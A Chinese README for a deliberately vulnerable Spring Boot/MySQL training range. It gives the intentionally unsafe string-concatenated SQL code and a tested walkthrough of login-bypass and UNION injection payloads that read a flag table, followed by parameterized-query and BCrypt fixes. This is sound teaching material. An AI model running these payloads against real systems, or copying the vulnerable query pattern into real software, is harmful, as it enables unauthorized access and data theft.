# SQL 注入（Java · Spring Boot · Tomcat · MySQL）

> CNS-A 题强化版 · 组员1 靶场场景 #1 · `sqli-java-spring`
>
> **教学靶场声明**：本场景的应用源码**故意包含 SQL 注入漏洞**，仅用于本地隔离环境中的网络安全教学与演练，禁止部署到公网或任何生产环境。

---

## 一、场景概览

| 项目 | 内容 |
|---|---|
| 场景 ID | `sqli-java-spring` |
| 漏洞类别 | SQL 注入（SQLi），OWASP **A03:2021 – Injection** |
| 技术栈 | Java 17 · Spring Boot 3.3.5 · 内嵌 Tomcat 10.1.31 · MySQL 8.4（JDBC 直连） |
| 难度 | ★★（easy，适合作为 W1 主链联调场景） |
| 应用端口 | 容器内 `8080`（MySQL 仅监听容器内 `127.0.0.1:3306`，不对外暴露） |
| 容器形态 | **单容器 + 内置 MySQL**，统一入口 `docker-compose.yml` |
| 内存 / CPU 限制 | `768m` / `1.0`，非 root 运行（uid/gid `10001`） |
| flag 位置 | MySQL 表 `range_app.secret_flags`（`id=1` 的 `flag` 列） |
| 通关校验 | `POST /verify`，入参 `{"flag":"..."}`，返回 `{"passed":true|false}` |
| 漏洞点 | ① `POST /login` 登录绕过；② `GET /api/assets?id=` UNION 注入拖出 flag 表 |
| 修复对照 | JDBC / MyBatis 参数化查询（`?` / `#{}`）+ 密码慢哈希 + 最小权限 + 错误信息收敛 |

---

## 二、交付物清单（对照《调度需求文档》）

目录按最新《调度需求文档》的约定命名为 `challenges/sqli-java-spring/`，与 `meta.json` 的 `id` 一致。

```
challenges/sqli-java-spring/
├── docker-compose.yml              # 统一调度入口（服务名 app，环境变量 FLAG 注入，768m 限制）
├── Dockerfile                      # 单容器镜像：Temurin 17 JRE + MySQL 8.4 发行组件
├── meta.json                       # 场景元数据契约（给组员2 调度器消费）
├── flag.txt                        # 开发默认 flag（生产由调度器通过 FLAG 覆盖）
├── app/
│   └── sqli-java-spring.jar        # src/ 源码的预构建可执行 JAR（离线构建用，约 23.5MB）
├── docker/
│   ├── entrypoint.sh               # 容器入口：初始化 MySQL → 建库建表 → 写入 FLAG → 启动应用
│   ├── my.cnf                      # 内置 MySQL 低内存配置
│   └── init/
│       ├── 01-schema.sql           # 建库、建用户、建 users/assets/secret_flags 表
│       └── 02-seed.sql             # 演示账号与资产台账种子数据
├── src/                            # Maven 工程源码（漏洞应用，Java 17）
│   ├── pom.xml
│   └── src/main/
│       ├── java/com/cnsrange/sqli/
│       │   ├── SqliApplication.java
│       │   ├── controller/{PageController,AuthController,AssetController,VerifyController}.java
│       │   ├── service/AuthService.java
│       │   └── model/LoginUser.java
│       └── resources/
│           ├── application.yml
│           └── static/{login.html,dashboard.html}
├── scripts/
│   └── smoke_test.py               # 端到端冒烟测试（仅 Python 标准库，20 项断言）
├── docs/evidence/                  # 验证截图、冒烟测试输出、验证报告
│   ├── 01-login.png
│   ├── 02-admin-dashboard-sqli-bypass.png
│   ├── 03-union-injection-result.png
│   ├── smoke-test-output.txt
│   └── verification-report.md
└── README.md                       # 本文档：漏洞说明、攻击步骤、修复对照、验证记录
```

`meta.json` 关键字段（完整内容见文件）：

```json
{
  "id": "sqli-java-spring",
  "compose": "docker-compose.yml",
  "appService": "app",
  "appPort": 8080,
  "memoryLimit": "768m",
  "flagType": "env",
  "verifyPath": "/verify",
  "timeoutMinutes": 30
}
```

---

## 三、架构与启动流程

```
┌──────────────────────────── 单个 Docker 容器（非 root，uid 10001，mem 768m）────────────────────────────┐
│                                                                                                        │
│  0.0.0.0:8080  ← 仅此端口对外                                                                           │
│  ┌──────────────────────────────┐        JDBC 127.0.0.1:3306        ┌──────────────────────────────┐   │
│  │ Spring Boot 3.3.5 + 内嵌Tomcat │ ───────────────────────────────▶ │ MySQL 8.4（仅监听 127.0.0.1） │   │
│  │  /login  /api/assets  /verify │                                   │  range_app.users            │   │
│  │  /api/login /api/me /healthz  │                                   │  range_app.assets           │   │
│  └──────────────────────────────┘                                   │  range_app.secret_flags ◀FLAG│   │
│             ▲                                                                                         │
│             └── entrypoint.sh：首次初始化 datadir → 启动 mysqld → 执行 init SQL → 写入 FLAG → 启动 JAR │
└────────────────────────────────────────────────────────────────────────────────────────────────────────┘
```

`docker/entrypoint.sh` 启动顺序：

1. 首次启动执行 `mysqld --initialize-insecure` 初始化数据目录 `/home/range/mysql/data`（同一容器重启会复用，不会重复初始化）。
2. 后台启动 `mysqld`，通过本地 socket 等待就绪（最长 90 秒）。
3. 执行 `01-schema.sql`（建库、建 `range_app` 账号、建三张表）和 `02-seed.sql`（种子数据），全部幂等。
4. 读取环境变量 `FLAG`；若未注入则回退读取镜像内 `/app/flag.txt`（仅开发用）。对值做 SQL 转义后写入 `secret_flags(id=1, flag)`，重启时更新为当前注入值。日志不打印 flag。
5. 启动 `java -jar /app/app.jar`。容器停止时转发 SIGTERM 给 Java 并关闭 MySQL。

**为什么镜像不直接 `apt install mysql-server` / `mvn package`？** 构建期不依赖容器内访问外网。预构建 JAR 已放在 `app/`，运行镜像以本地官方 `eclipse-temurin:17-jre-jammy` 为基础，从官方 `mysql:8.4` 镜像复制 MySQL 服务端、客户端、插件、共享库；`docker compose up -d --build` 在内网/离线环境也能构建（只需本机已有所述基础镜像，或 Docker 能拉到它们）。

重新从源码生成 JAR（需要 JDK 17+、Maven 3.9+，宿主机的 Maven 仓库需可联网）：

```powershell
cd src
mvn clean package -DskipTests
copy target\sqli-java-spring.jar ..\app\sqli-java-spring.jar
cd ..
docker compose up -d --build
```

> 构建阶段不需要容器内 Maven；本场景交付的 `app/sqli-java-spring.jar` 即由上述源码以 JDK 21 编译、`release 17` 目标字节码生成，并已在本机实测运行。

---

## 四、快速开始

在场景目录 `challenges/sqli-java-spring/` 下执行（Windows PowerShell；Windows PowerShell 中请用 `curl.exe` 而非别名 `curl`）：

```powershell
# 构建并启动（首次约 15~20 秒就绪）
docker compose up -d --build

# 查看状态与日志
docker compose ps
docker compose logs -f app

# 浏览器访问
# http://127.0.0.1:8080

# 健康检查
curl.exe -sS http://127.0.0.1:8080/healthz
# {"status":"UP","db":"UP"}

# 停止并销毁实例（容器可写层内的数据库随容器一并删除）
docker compose down
```

Bash（Git Bash / WSL / Linux）等价命令：`docker compose up -d --build`、`docker compose ps`、`docker compose down`。

### 4.1 注入自定义 flag（调度器等价操作）

```powershell
# PowerShell
$env:FLAG = 'flag{my-unique-instance-flag}'
$env:HOST_PORT = '18081'      # 可选：多实例时改宿主端口；默认 8080
docker compose -p my-project up -d --build
Remove-Item Env:FLAG, Env:HOST_PORT
```

```bash
# Bash
FLAG='flag{my-unique-instance-flag}' HOST_PORT=18081 docker compose -p my-project up -d --build
```

每个实例必须使用不同的 `FLAG`。已实测两个实例同时运行时，实例 B 的 `/verify` 接受它自己的自定义 flag 并拒绝实例 A 的 flag，实例 A 同样拒绝实例 B 的 flag（详见验证报告）。

### 4.2 给组员2 调度器的对接要点

| 项目 | 约定 |
|---|---|
| 服务名 / 镜像 | compose service `app`；镜像 `cns-range/sqli-java-spring:latest` |
| 拉起 / 回收 | `docker compose -p <instance-project> up -d` / `docker compose -p <instance-project> down` |
| 并发实例 | compose **未设置** `container_name`，调度器用不同 `-p` 项目名即可并发启动同一场景多个实例 |
| flag 注入 | 环境变量 `FLAG=<唯一值>`（`meta.flagType = env`）；实例首次启动自举到 MySQL `secret_flags` 表 |
| 端口 | 容器内 `8080`；`HOST_PORT` 可覆盖宿主端口（`HOST_PORT=0` 可让 Docker 随机分配，再由调度器查询映射 / 反代）；最终以 `meta.appPort` 为准 |
| 通关校验 | 调度器将用户提交的 flag POST 到实例 `http://<实例>:8080/verify`，`Content-Type: application/json`，请求体 `{"flag":"用户提交值"}`，根据响应 `passed` 布尔值记录通关 |
| 健康检查 | `GET /healthz`（应用+数据库均可用返回 200 `{"status":"UP","db":"UP"}`），compose 已内置 HEALTHCHECK |
| 资源限制 | compose 已设置 `mem_limit: 768m`、`cpus: 1.0`、`pids_limit: 256`、`user: "10001:10001"`；调度器可按 `meta.memoryLimit` 覆盖 |
| 网络隔离 | MySQL 只绑定容器内 `127.0.0.1`，仅 `8080` 发布；实例间由调度器使用独立 compose 项目网络 |

> 说明：即使未传 `FLAG`，compose 也会给开发默认值 `flag{dev_sqli_java_spring_2026}`（与 `flag.txt` 一致）；生产调度必须显式注入唯一值，不能依赖默认值。

---

## 五、接口契约

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | 登录页（`login.html`） |
| POST | `/login` | 表单登录（`application/x-www-form-urlencoded`，字段 `username`/`password`）。成功 `302 → /dashboard`，失败 `302 → /?error=1`。**存在 SQL 注入** |
| POST | `/api/login` | JSON 登录 `{"username":"...","password":"..."}`。成功 `200 {"success":true,"user":{...}}` 并下发 `JSESSIONID`，失败 `401 {"success":false,...}`。与表单登录共用同一漏洞查询 |
| GET | `/api/me` | 已登录返回 `{"id","username","displayName","role"}`；未登录 `401` |
| GET | `/logout` | 销毁会话并 `302 → /?error=loggedout` |
| GET | `/dashboard` | 受保护的资产查询页面，未登录 `302 → /?error=login_required` |
| GET | `/api/assets?id=<值>` | 需要登录会话。正常返回 `{"query":"实际执行的SQL","count":N,"data":[{id,asset_name,category,owner},...]}`；SQL 报错返回 `500 {"error":"SQL 执行失败","detail":"...","query":"..."}`。**存在 UNION 注入** |
| POST | `/verify` | **通关校验**。请求 `{"flag":"..."}` → `200 {"passed":true|false}`。从 MySQL `secret_flags` 读取期望值并做恒定时间比较（提交值首尾空白会被忽略）；缺失/非字符串 `flag` 返回 `passed:false`；数据库不可用返回 `503 {"passed":false,"error":"..."}` |
| GET | `/healthz` | 健康检查，`SELECT 1` 成功返回 `200 {"status":"UP","db":"UP"}`，否则 `503` |

`/verify` 示例：

```powershell
$base = 'http://127.0.0.1:8080'
(Invoke-WebRequest -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body '{"flag":"wrong"}' -UseBasicParsing).Content
# {"passed":false}

$body = @{ flag = 'flag{dev_sqli_java_spring_2026}' } | ConvertTo-Json -Compress
(Invoke-WebRequest -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $body -UseBasicParsing).Content
# {"passed":true}
```

```bash
# Bash / Git Bash
curl -s -X POST http://127.0.0.1:8080/verify -H 'Content-Type: application/json' -d '{"flag":"flag{dev_sqli_java_spring_2026}"}'
```

> PowerShell 中不要用 `curl.exe -d '{"flag":"..."}'` 直接拼 JSON：Windows PowerShell 5.1 可能吞掉内部双引号导致 400；请像上面那样用 `Invoke-WebRequest`/`Invoke-RestMethod` 的 `-Body`，或对 JSON 双引号做转义。

---

## 六、漏洞说明

应用是一个虚构的内部「运维资产管理系统」：登录后可检索资产台账。**两处漏洞均为最典型的 SQL 字符串拼接**，不是引入现成漏洞靶场，代码全部为本场景独立编写。

**页面风格与提示收敛**：登录页与资产查询页均采用与 XSS 场景一致的浅色简洁布局（`#f4f6f9` 背景、白色卡片、蓝色主按钮、顶部简洁导航），不再使用深色企业面板风格。页面上**不显示**管理员公告、漏洞提示、表名、实际执行的 SQL 语句或原始 JSON 调试信息；查询失败时只显示通用的“查询失败，请检查输入的资产编号”。接口 `/api/assets` 仍保留 `query`/`detail` 字段供自动化测试与教学分析使用，但不在页面渲染。Flag 由 `fd` 平台「提交 Flag」调用实例 `/verify` 校验，页面本身不内置提交框。

### 漏洞点 1：登录接口 SQL 注入（认证绕过）

位置：`src/src/main/java/com/cnsrange/sqli/service/AuthService.java` 的 `authenticate()`。

```java
// 故意不安全的写法
String sql = "SELECT id, username, display_name, role FROM users "
        + "WHERE username = '" + username + "' AND password = '" + password + "'";
List<Map<String, Object>> rows = jdbcTemplate.queryForList(sql);
```

用户名和密码原样拼进 SQL，再交给 `Statement` 执行。提交用户名 `admin' or '1'='1`、密码任意时，实际执行：

```sql
SELECT id, username, display_name, role FROM users WHERE username = 'admin' or '1'='1' AND password = 'whatever'
```

MySQL 中 `AND` 优先级高于 `OR`，条件变成 `username='admin' OR ('1'='1' AND password='whatever')`。`username='admin'` 为真，因此无需知道管理员密码即返回 `admin` 行，登录成功并建立 `ADMIN` 会话。其他可用 payload：`admin' -- `、`' OR 1=1 -- `、`admin' or '1'='1'#`。

> 附带的反面设计：`users.password` 存明文、登录 SQL 直接比较密码，违背密码应使用 bcrypt/Argon2 慢哈希存储的原则（见修复对照）。

### 漏洞点 2：资产查询接口 SQL 注入（UNION 注入读取 flag）

位置：`src/src/main/java/com/cnsrange/sqli/controller/AssetController.java` 的 `getAsset()`。

```java
// 故意不安全的写法：id 为 String，未做任何过滤或类型转换
String sql = "SELECT id, asset_name, category, owner FROM assets WHERE id = " + id;
List<Map<String, Object>> rows = jdbcTemplate.queryForList(sql);
```

接口要求已登录会话（`JSESSIONID`）。正常请求 `?id=1` 返回 4 列资产记录；输入被原样拼接，因此可以使用 `ORDER BY` 探测列数、用 `UNION SELECT` 追加任意查询结果。`secret_flags` 表只有 `id INT`、`flag VARCHAR(255)` 两列，flag 位于 `id=1` 的 `flag` 列。教学场景故意在 500 响应中回显 SQL 报错与拼接后的语句，便于观察注入效果。

UI 上，SQL 注入绕过登录成为 `ADMIN` 后进入浅色「资产查询」页面，页面只提供资产编号检索与结果表格，不再展示任何漏洞提示、表名、SQL 调试语句或管理员公告；通过登录绕过 → 资产查询 UNION 注入 → 提交 flag 的路径需要参与者自行分析。普通分析员账号 `analyst / analyst123` 也可登录体验正常功能（不泄露管理员密码）。

---

## 七、攻击步骤（已逐项实测）

### 7.1 浏览器手动通关

1. 打开 `http://127.0.0.1:8080`，看到浅色简洁的「账号登录」页面。
2. **登录绕过**：用户名输入 `admin' or '1'='1`，密码随意（例如 `whatever`），点击「登录」。
3. 页面跳转到浅色的「资产查询」页面，右上角显示当前用户 **系统管理员（admin）**；页面仅有资产编号搜索框和结果表格，没有管理员公告、SQL 语句或调试信息。
4. **UNION 注入**：在「资产编号 ID」输入框（文本输入框，不限制数字）填入：

   ```
   -1 UNION SELECT 1,flag,3,4 FROM secret_flags-- -
   ```

   点击「查询」。结果表格返回 1 条记录：`ID=1`，**资产名称列显示 flag**，`分类=3`、`负责人=4` 是 UNION 的占位列。页面不显示 SQL 语句与原始响应，需要通过表格回显读取结果；flag 由 `fd` 平台提交校验（或直接调用 `/verify`）。
5. 把读出的 flag 提交到平台（平台后端会转发到实例 `POST /verify`）；本地可直接用上面的 `Invoke-WebRequest`/curl 验证，返回 `{"passed":true}`。

![登录页](docs/evidence/01-login.png)

![SQL 注入绕过登录后的浅色资产查询页面](docs/evidence/02-admin-dashboard-sqli-bypass.png)

![UNION 注入回显 flag](docs/evidence/03-union-injection-result.png)

### 7.2 命令行 / 脚本复现（Windows PowerShell）

```powershell
$base = 'http://127.0.0.1:8080'

# 1) 未登录访问资产接口 -> 401
curl.exe -sS -i "$base/api/assets?id=1"

# 2) 登录 SQL 注入绕过，保存 JSESSIONID 到 cookies.txt；期望 302 -> /dashboard
curl.exe -sS -c cookies.txt -o NUL -w "%{http_code} -> %{redirect_url}`n" --data-urlencode "username=admin' or '1'='1" --data-urlencode "password=whatever" "$base/login"

# 3) 确认当前会话是管理员
curl.exe -sS -b cookies.txt "$base/api/me"
# {"id":1,"username":"admin","displayName":"系统管理员","role":"ADMIN"}

# 4) 正常查询 id=1
curl.exe -sS -b cookies.txt "$base/api/assets?id=1"

# 5) 列数探测：ORDER BY 4 正常，ORDER BY 5 报 Unknown column '5' in 'order clause'
curl.exe -sS -b cookies.txt -G --data-urlencode "id=1 ORDER BY 4-- -" "$base/api/assets"
curl.exe -sS -b cookies.txt -G --data-urlencode "id=1 ORDER BY 5-- -" "$base/api/assets"

# 6) 枚举当前库表名 -> assets,secret_flags,users
curl.exe -sS -b cookies.txt -G --data-urlencode "id=-1 UNION SELECT 1,GROUP_CONCAT(table_name),3,4 FROM information_schema.tables WHERE table_schema=database()-- -" "$base/api/assets"

# 7) 枚举 secret_flags 列名 -> flag,id
curl.exe -sS -b cookies.txt -G --data-urlencode "id=-1 UNION SELECT 1,GROUP_CONCAT(column_name),3,4 FROM information_schema.columns WHERE table_schema=database() AND table_name='secret_flags'-- -" "$base/api/assets"

# 8) UNION 注入拖出 flag（asset_name 列回显）
curl.exe -sS -b cookies.txt -G --data-urlencode "id=-1 UNION SELECT 1,flag,3,4 FROM secret_flags-- -" "$base/api/assets"
# ... "data":[{"id":1,"asset_name":"flag{dev_sqli_java_spring_2026}","category":"3","owner":"4"}]

# 9) /verify 判定
$body = @{ flag = 'flag{dev_sqli_java_spring_2026}' } | ConvertTo-Json -Compress
Invoke-RestMethod -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $body
# passed
# True
```

Bash（Git Bash）等价关键命令：

```bash
curl -s -c cookies.txt -o /dev/null -w '%{http_code} %{redirect_url}\n' \
  --data-urlencode "username=admin' or '1'='1" --data-urlencode 'password=whatever' \
  http://127.0.0.1:8080/login
curl -s -b cookies.txt -G --data-urlencode "id=-1 UNION SELECT 1,flag,3,4 FROM secret_flags-- -" \
  http://127.0.0.1:8080/api/assets
curl -s -X POST http://127.0.0.1:8080/verify -H 'Content-Type: application/json' \
  -d '{"flag":"flag{dev_sqli_java_spring_2026}"}'
```

> 说明：MySQL 的 `--` 注释后必须跟一个空格（或换行），所以 payload 写作 `-- -`；`--data-urlencode` 或浏览器 `encodeURIComponent` 会自动编码空格。`-1` 常被选用是因为不存在 id 为 -1 的资产，使 UNION 只返回注入的那一行；用 `0` 或 `1` 也可以，只要结果集中能看到追加行。

### 7.3 一键冒烟测试

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:8080 --expected-flag "flag{dev_sqli_java_spring_2026}"
```

脚本仅使用 Python 标准库，按访问控制、登录注入、正常查询、报错探测、列数探测、information_schema 枚举、UNION 取 flag、`/verify` 正反例、正常分析员登录、退出会话，并额外检查“仪表盘页面不显示管理员公告/SQL 调试/原始响应提示”共 20 项断言逐项输出 `[PASS]`，全部通过时退出码为 0。本机实测输出见 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)：**20/20 通过**。

---

## 八、修复对照

| 漏洞根因 | 修复措施 | 本场景修复示例 |
|---|---|---|
| 登录 SQL 拼接用户名/密码 | **参数化查询** + 密码慢哈希 | `WHERE username = ?` 只绑定用户名；用 BCrypt 校验密码，不把密码拼进 SQL |
| 资产查询拼接 `id` | **参数化查询** + 强类型入参 | `WHERE id = ?` 并 `ps.setLong(1, id)`；Controller 用 `@RequestParam long id`，非数字直接 400 |
| MyBatis 动态 SQL 误用 `${}` | 改用 `#{}` 预编译占位符 | `WHERE id = #{id}`；排序字段等无法参数化的位置使用白名单映射，绝不拼接用户输入 |
| 数据库账号权限过大 | **最小权限** + 验证逻辑隔离 | 应用账号只授予所需表/列权限；flag 校验可由独立服务或只保存哈希，避免单点注入即读走全部敏感数据（纵深防御，不替代参数化） |
| SQL 报错回显给用户 | 统一异常处理 + 服务端日志 | 客户端只返回通用错误，详细 SQL/堆栈仅写内部日志 |
| 明文密码、靠 SQL 比较密码 | BCrypt / Argon2id 存储哈希，登录按用户名取哈希后在应用内校验 | 代码见下 |

### 8.1 登录接口修复（JDBC 参数化 + BCrypt）

```java
// 修复后：仅按用户名参数化查询，密码用慢哈希在应用层校验
public Optional<LoginUser> authenticate(String username, String rawPassword) {
    String sql = "SELECT id, username, password_hash, display_name, role FROM users WHERE username = ?";
    List<UserRow> rows = jdbcTemplate.query(
            sql,
            (rs, rowNum) -> new UserRow(rs.getLong("id"), rs.getString("username"),
                    rs.getString("password_hash"), rs.getString("display_name"), rs.getString("role")),
            username);
    if (rows.isEmpty()) {
        return Optional.empty();
    }
    UserRow row = rows.get(0);
    // passwordEncoder 为 BCryptPasswordEncoder（或 Argon2PasswordEncoder）Bean
    if (!passwordEncoder.matches(rawPassword, row.passwordHash())) {
        return Optional.empty();
    }
    return Optional.of(new LoginUser(row.id(), row.username(), row.displayName(), row.role()));
}

private record UserRow(long id, String username, String passwordHash, String displayName, String role) {}
```

对应数据库需将 `users.password` 改为保存 BCrypt 哈希的 `password_hash` 列（原明文密码统一重置并迁移为哈希）。修复后即使用户名传入 `admin' or '1'='1`，也会被当作普通字符串去匹配 `username = ?`，查不到该用户，登录失败；`admin' -- ` 同理。

### 8.2 资产查询修复（JDBC 参数化 + 强类型）

```java
// Controller：id 声明为 long，非数字（包括带引号/UNION 的 payload）在参数绑定阶段直接返回 400
@GetMapping("/api/assets")
public ResponseEntity<Map<String, Object>> getAsset(@RequestParam(name = "id", defaultValue = "1") long id,
                                                    HttpServletRequest request) {
    if (!isLoggedIn(request)) {
        return ResponseEntity.status(HttpStatus.UNAUTHORIZED).body(Map.of("error", "未登录或会话已过期"));
    }
    // DAO/Service：预编译占位符，id 只作为参数值，永远不会改变 SQL 结构
    List<Map<String, Object>> rows = jdbcTemplate.queryForList(
            "SELECT id, asset_name, category, owner FROM assets WHERE id = ?", id);
    return ResponseEntity.ok(Map.of("count", rows.size(), "data", rows));
}
```

修复后 `?id=1 OR 1=1`、`?id=1 ORDER BY 5`、`?id=-1 UNION SELECT ...` 均无法改变 SQL 语义：要么因不是合法整数被拒绝，要么被当作一个不存在的 id 参数值，只返回 0 行；响应中也不再回显 SQL 错误与拼接语句。

### 8.3 MyBatis 写法对照（供后续场景复用）

```xml
<!-- 漏洞写法：${} 是文本替换，等价于字符串拼接 -->
<select id="findById" resultType="Asset">
  SELECT id, asset_name, category, owner FROM assets WHERE id = ${id}
</select>

<!-- 安全写法：#{} 生成 PreparedStatement 的 ? 占位符并绑定参数 -->
<select id="findById" resultType="Asset">
  SELECT id, asset_name, category, owner FROM assets WHERE id = #{id}
</select>
```

### 8.4 修复后的回归验证建议

- 用 `admin' or '1'='1`、`' OR 1=1 -- `、`admin' -- ` 登录，均应失败且不产生管理员会话。
- 用 `?id=-1 UNION SELECT 1,flag,3,4 FROM secret_flags-- -`、`?id=1 ORDER BY 5-- -` 查询，应返回 400 或空数据，**绝不能**返回 flag 或 SQL 错误细节。
- 正常账号 `analyst / analyst123`、正常 `?id=1` 查询仍工作；管理员正常登录（密码经 BCrypt 校验）工作；旧明文密码迁移为哈希。
- 现有漏洞版冒烟测试脚本针对漏洞版断言，修复后应改为断言上述攻击全部被拦截；本交付保留漏洞版供教学使用，修复示例仅作文档对照，不改变靶场行为。

---

## 九、验证记录

测试环境：Windows 11 宿主机 · Docker 29.10.2 / Docker Compose v5.8.1 · Git Bash & Windows PowerShell 5.1 · Python 3.14 · Microsoft Edge 无头模式（截图）。完整记录与证据见 [`docs/evidence/verification-report.md`](docs/evidence/verification-report.md)。

| 验证项 | 结果 |
|---|---|
| 镜像构建（离线拼装，不访问 Maven/apt） | ✅ 成功，镜像 `cns-range/sqli-java-spring:latest` 约 670MB |
| 首次启动自举（初始化 MySQL 8.4.13 → 建表 → 写入 FLAG → 启动 Spring Boot 3.3.5 / Tomcat 10.1.31 / Java 17） | ✅ 约 15~20 秒后 `healthy`，`/healthz` 返回 `{"status":"UP","db":"UP"}` |
| 运行用户（非 root） | ✅ `entrypoint.sh`、`mysqld`、`java` 进程均为 uid/gid `10001(range)` |
| 内存限制 768m 下运行 | ✅ 实测 `docker stats` 约 **250.1~312.1 MiB / 768 MiB（32.6%~40.6%）**（含 30 个并发请求及最终重建冒烟测试复测），无 OOM/重启 |
| 未登录访问 `/api/assets` | ✅ 401 |
| 错误密码普通登录 | ✅ 302 → `/?error=1` |
| 登录 SQL 注入 `admin' or '1'='1` | ✅ 302 → `/dashboard`，`/api/me` 返回 `admin / ADMIN` |
| 正常资产查询 `?id=1` | ✅ 返回「核心业务网关」等台账数据 |
| 报错探测 `?id=1'` | ✅ 500 且 `detail` 泄露 MySQL SQL 语法错误，`query` 回显拼接 SQL |
| 列数探测 ORDER BY 4 / 5 | ✅ 4 成功，5 报 `Unknown column '5' in 'order clause'` |
| information_schema 表名 / 列名枚举 | ✅ `assets,secret_flags,users`；`secret_flags` 列为 `flag,id` |
| UNION 注入拖出 flag | ✅ `asset_name` 回显 `flag{dev_sqli_java_spring_2026}` |
| `POST /verify` 错误/缺失 flag | ✅ `200 {"passed":false}` |
| `POST /verify` 正确 flag | ✅ `200 {"passed":true}` |
| 独立注入实例 B 自定义 `FLAG=flag{custom-instance-b-9f3a7c2e}` | ✅ 实例 B 的 UNION 读到自定义值，B 的 `/verify` 接受它、拒绝开发默认 flag；实例 A 的 `/verify` 拒绝该自定义 flag（双向隔离，不写死） |
| 同容器 `docker compose restart` | ✅ 复用已初始化数据目录，约 6 秒恢复 `healthy`，`/verify` 仍接受当前 flag |
| 自动化冒烟测试 `scripts/smoke_test.py` | ✅ **20/20 通过**（含“页面不显示管理员公告/SQL 调试/原始响应提示”断言），输出存档于 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt) |
| 真实浏览器截图 | ✅ [`01-login.png`](docs/evidence/01-login.png)、[`02-admin-dashboard-sqli-bypass.png`](docs/evidence/02-admin-dashboard-sqli-bypass.png)、[`03-union-injection-result.png`](docs/evidence/03-union-injection-result.png) |

---

## 十、边界说明与注意事项

1. **仅教学使用**：漏洞是刻意保留的。不要暴露到公网、校园网公共网段或生产环境；建议只在调度器分配的内网隔离网络中使用。
2. **flag 生命周期**：期望值不写死在镜像层或源码里，而是每次实例启动由调度器通过 `FLAG` 注入并写入数据库；镜像内的 `flag.txt` 只是开发默认值。重建容器（`down` 后 `up` 或重新申请实例）会得到全新数据目录，需重新注入并写入新 flag；同一容器 restart/start 会复用数据目录并重新自举当前 `FLAG`。
3. **数据库端口不对外**：MySQL 只监听容器内 `127.0.0.1:3306`，compose 只发布 `8080`；容器内数据库静态口令仅用于本机自举，不能作为生产凭据。
4. **容器数据为临时数据**：没有挂载命名卷；`docker compose down` 后数据随容器可写层删除。若调度器需要持久化通关/会话状态，由平台侧自己保存，不依赖靶场容器。
5. **单用户单实例模型**：会话 Cookie（`JSESSIONID`）为有状态登录；如果多个用户在调度器层被路由到同一实例，会共享同一容器数据库和会话上下文，所以调度器必须为每个用户分配独立实例（《调度需求文档》已要求）。
6. **目录命名**：`调度需求文档.md` 使用 `challenges/sqli-java-spring/`（与 `meta.json.id` 一致）；较早的《场景清单与技术栈矩阵》第四节写的是 `challenges/sql-injection/java-spring/`。本交付以最新的调度契约为准；如仓库最终统一采用旧路径，只需整体移动本目录，`meta.json.id`、compose 服务名和所有接口均不变。
